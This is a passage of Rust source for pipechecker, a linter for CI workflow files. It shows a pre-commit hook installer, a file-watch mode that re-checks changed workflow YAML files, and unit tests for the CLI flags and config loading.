WORKFLOW_FILES=$(git diff --cached --name-only | grep -E '(\.github/workflows|\.gitlab-ci|\.circleci).*\.ya?ml$')

if [ -n "$WORKFLOW_FILES" ]; then
    if command -v pipechecker &> /dev/null; then
        pipechecker --all --strict
        if [ $? -ne 0 ]; then
            echo ""
            echo "❌ Workflow validation failed!"
            echo "Fix errors above or use 'git commit --no-verify' to skip"
            exit 1
        fi
        echo "✅ All workflows valid!"
    else
        echo "⚠️  pipechecker not installed, skipping"
    fi
fi
"#;

    if hook_path.exists() {
        eprint!("⚠️  Pre-commit hook already exists. Overwrite? (y/N): ");
        use std::io::{self, BufRead};
        let stdin = io::stdin();
        let mut line = String::new();
        stdin.lock().read_line(&mut line).unwrap();
        if !line.trim().eq_ignore_ascii_case("y") {
            eprintln!("Cancelled");
            return;
        }
    }

    fs::write(hook_path, hook_content).expect("Failed to write hook");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = fs::metadata(hook_path).unwrap().permissions();
        perms.set_mode(0o755);
        fs::set_permissions(hook_path, perms).unwrap();
    }

    eprintln!("✅ Pre-commit hook installed!");
    eprintln!("   PipeChecker will run before every commit");
    eprintln!("   Use 'git commit --no-verify' to skip");
}

fn watch_mode(cli: &Cli) {
    eprintln!("👀 Watching for workflow changes...");
    eprintln!("   Press Ctrl+C to stop\n");

    // what a pass prints: always text, whatever --format says
    let style = Style {
        format: Format::Text,
        quiet: cli.effective_quiet(),
        verbose: cli.verbose,
    };
    let pass = |plan: &Plan| {
        let config = match load_config(cli) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("pipechecker: {e}");
                return;
            }
        };
        let started = Instant::now();
        let (reports, _) = audit_targets(plan, &config, audit_options(cli, &config), None, false);
        if reports.is_empty() && !plan.nothing_to_do.is_empty() {
            println!("{}", plan.nothing_to_do);
        } else {
            report::emit(&reports, plan.multi, &style, started.elapsed());
        }
    };

    // Initial audit pass, for what was asked for on the command line. A bare `--watch` checks the
    // whole project like a bare run does, but waits quietly when there is nothing to check yet.
    if cli.diff || cli.all || cli.file.is_some() || !files_in_folder(".").is_empty() {
        pass(&plan(cli));
    }

    use notify::{Config as WatchConfig, RecommendedWatcher, RecursiveMode, Watcher};
    use std::sync::mpsc::channel;

    let (tx, rx) = channel();
    let mut watcher = match RecommendedWatcher::new(tx, WatchConfig::default()) {
        Ok(w) => w,
        Err(e) => {
            eprintln!("Failed to initialize file watcher: {}", e);
            process::exit(1);
        }
    };

    let watch_path = if let Some(file) = &cli.file {
        Path::new(file)
    } else {
        Path::new(".")
    };

    if let Err(e) = watcher.watch(watch_path, RecursiveMode::Recursive) {
        eprintln!("Failed to watch {}: {}", watch_path.display(), e);
        process::exit(1);
    }

    let cwd = std::env::current_dir().ok();
    loop {
        match rx.recv() {
            Ok(Ok(event)) => {
                if matches!(
                    event.kind,
                    notify::EventKind::Modify(_) | notify::EventKind::Create(_)
                ) {
                    for path in event.paths {
                        let path_str = path.to_string_lossy();
                        // Only trigger if it's a workflow file or the explicitly passed file
                        if (cli.file.as_deref().is_some_and(|f| path_str.ends_with(f))
                            || path_str.contains(".github/workflows")
                            || path_str.contains(".gitlab-ci")
                            || path_str.contains(".circleci"))
                            && (path_str.ends_with(".yml") || path_str.ends_with(".yaml"))
                            && path.is_file()
                        {
                            eprintln!("\n🔄 File changed: {}", path.display());
                            let shown = cwd
                                .as_ref()
                                .and_then(|c| path.strip_prefix(c).ok())
                                .map(|p| plain(&p.to_string_lossy()))
                                .unwrap_or_else(|| plain(&path_str));
                            pass(&Plan {
                                targets: vec![Target {
                                    path: path_str.to_string(),
                                    display: shown,
                                }],
                                multi: false,
                                nothing_to_do: String::new(),
                            });
                        }
                    }
                }
            }
            Ok(Err(e)) => eprintln!("Watch error: {:?}", e),
            Err(_) => {
                eprintln!("Watch channel closed");
                break;
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cli(args: &[&str]) -> Cli {
        Cli::parse_from(std::iter::once("pipechecker").chain(args.iter().copied()))
    }

    #[test]
    fn defaults_are_text_and_lenient() {
        let c = cli(&[]);
        assert!(!c.effective_quiet());
        assert!(!c.effective_strict());
        assert_eq!(c.style().format, Format::Text);
        assert!(
            c.diff_branch.is_none(),
            "the base branch is found, not assumed"
        );
    }

    #[test]
    fn ci_means_quiet_strict_and_json() {
        let c = cli(&["--ci"]);
        assert!(c.effective_quiet());
        assert!(c.effective_strict());
        assert_eq!(c.style().format, Format::Json);
    }

    #[test]
    fn ci_does_not_override_an_explicit_format() {
        assert_eq!(
            cli(&["--ci", "--format", "sarif"]).style().format,
            Format::Sarif
        );
        assert_eq!(
            cli(&["--ci", "-f", "github"]).style().format,
            Format::Github
        );
    }

    #[test]
    fn strict_and_quiet_flags_work_alone() {
        assert!(cli(&["--strict"]).effective_strict());
        assert!(!cli(&["--strict"]).effective_quiet());
        assert!(cli(&["--quiet"]).effective_quiet());
        assert!(!cli(&["--quiet"]).effective_strict());
    }

    #[test]
    fn baseline_flags_exclude_each_other() {
        assert!(
            Cli::try_parse_from(["pipechecker", "--baseline", "a", "--write-baseline", "b"])
                .is_err()
        );
        assert!(Cli::try_parse_from(["pipechecker", "--baseline", "a"]).is_ok());
    }

    #[test]
    fn paths_are_shown_the_way_they_are_typed() {
        assert_eq!(
            plain("./.github/workflows/ci.yml"),
            ".github/workflows/ci.yml"
        );
        assert_eq!(
            plain(".\\.github\\workflows\\ci.yml"),
            ".github/workflows/ci.yml"
        );
        assert_eq!(plain("a/b.yml"), "a/b.yml");
    }

    #[test]
    fn config_switches_apply_on_top_of_the_file() {
        let c = cli(&["--no-permissions", "--no-schema"]);
        let config = load_config(&c).unwrap();
        assert!(!config.rules.permissions_check);
        assert!(!config.rules.schema_validation);
        assert!(config.rules.timeout_validation);
    }

    #[test]
    fn config_given_with_dash_dash_config_is_read() {
        let dir = std::env::temp_dir().join(format!("pc_main_cfg_{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let path = dir.join("config.yml");
        fs::write(&path, "rules:\n  permissions_check: false\n  PC011: info\n").unwrap();
        let c = cli(&["--config", path.to_str().unwrap()]);
        let config = load_config(&c).unwrap();
        assert!(!config.rules.permissions_check);
        assert!(config.codes.contains_key("PC011"));
        let _ = fs::remove_dir_all(&dir);
        assert!(
            load_config(&c).is_err(),
            "a missing --config file is an error"
        );
    }

    #[test]
    fn every_rule_code_can_be_explained() {
        for code in rule_codes::ALL {
            explain_rule(code);
        }
        explain_rule("pc001");
    }

    #[test]
    fn a_folder_gives_its_workflows_sorted() {
        let dir = std::env::temp_dir().join(format!("pc_main_dir_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("flows")).unwrap();
        for f in ["b.yml", "a.yaml", "notes.txt"] {
            fs::write(dir.join("flows").join(f), "on: push\n").unwrap();
        }
        let got: Vec<String> = files_in_folder(dir.join("flows").to_str().unwrap())
            .into_iter()
            .map(|t| t.display)
            .collect();
        assert_eq!(got.len(), 2);
        assert!(
            got[0].ends_with("a.yaml") && got[1].ends_with("b.yml"),
            "{got:?}"
        );
        let _ = fs::remove_dir_all(&dir);
    }
}
